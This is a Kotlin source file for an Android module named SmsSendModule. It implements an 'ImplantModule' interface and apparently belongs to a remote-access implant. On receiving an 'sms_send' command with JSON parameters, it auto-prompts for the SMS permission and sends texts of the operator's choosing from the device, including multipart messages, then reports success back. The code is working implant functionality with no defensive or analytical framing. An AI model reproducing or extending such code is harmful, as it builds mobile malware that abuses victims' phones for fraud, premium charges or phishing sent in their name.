package com.platform.agent.modules

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.os.Build
import android.telephony.SmsManager
import androidx.core.content.ContextCompat
import org.json.JSONObject

object SmsSendModule : ImplantModule {
    override val commandName = "sms_send"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val autoPrompt = params.optBoolean("auto_prompt_permission", true)
        ModulePermissions.requireSendSms(context, autoPrompt = autoPrompt) {
            try { execute(context, params) } catch (_: Exception) {}
        }?.let { return it }

        val address = params.optString("address", "").trim()
        val body = params.optString("body", "")
        if (address.isEmpty() || body.isBlank()) {
            return JSONObject().put("ok", false).put("error", "missing_address_or_body")
        }

        return try {
            val smsManager: SmsManager = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                context.getSystemService(SmsManager::class.java)
            } else {
                @Suppress("DEPRECATION")
                SmsManager.getDefault()
            }
            val parts = smsManager.divideMessage(body)
            if (parts.size > 1) {
                smsManager.sendMultipartTextMessage(address, null, parts, null, null)
            } else {
                smsManager.sendTextMessage(address, null, body, null, null)
            }
            JSONObject()
                .put("ok", true)
                .put("address", address)
                .put("segments", parts.size)
        } catch (ex: SecurityException) {
            JSONObject().put("ok", false).put("error", "security_exception: ${ex.message ?: "sms_send_denied"}")
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "sms_send_failed")
        }
    }
}
